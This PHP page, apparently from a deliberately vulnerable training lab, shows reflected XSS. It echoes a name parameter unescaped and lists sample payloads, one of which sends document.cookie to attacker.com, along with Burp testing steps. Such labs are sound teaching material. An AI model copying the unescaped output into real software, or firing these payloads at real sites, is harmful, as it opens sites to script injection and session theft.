<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'XSS Reflected';
include '../includes/header.php';
$name = $_GET['name'] ?? '';
if($name) siem_log($conn,'ALERT','XSS_REFLECTED',"Reflected XSS attempt: $name",$name);
?>
<div class="container">
<div class="page-title">🔥 XSS — Reflected (GET)</div>
<div class="page-desc">ID: xss-01 | HIGH — Input reflected directly without sanitization</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">👋 Greeting App</div>
  <form method="GET">
    <div class="form-group"><label>Your Name</label><input type="text" name="name" value="<?php echo $_GET['name'] ?? ''; ?>" placeholder="Enter your name"></div>
    <button type="submit" class="btn btn-danger">Say Hello!</button>
  </form>
  <?php if($name): ?>
  <div style="margin-top:14px;padding:16px;background:var(--bg3);border-radius:6px;">
    Hello, <?php echo $name; ?>! <!-- INTENTIONALLY VULNERABLE - NO htmlspecialchars -->
  </div>
  <?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 XSS Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Payloads — Enter in Name field</div>
  <code>&lt;script&gt;alert(1)&lt;/script&gt;</code><br>
  <code>&lt;img src=x onerror=alert(document.cookie)&gt;</code><br>
  <code>&lt;svg onload=alert(document.domain)&gt;</code><br>
  <code>&lt;script&gt;fetch('http://attacker.com?c='+document.cookie)&lt;/script&gt;</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp Steps</div>
  1. Intercept GET request in Burp<br>
  2. Send to Repeater<br>
  3. Modify name= parameter<br>
  4. Check response for reflection
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
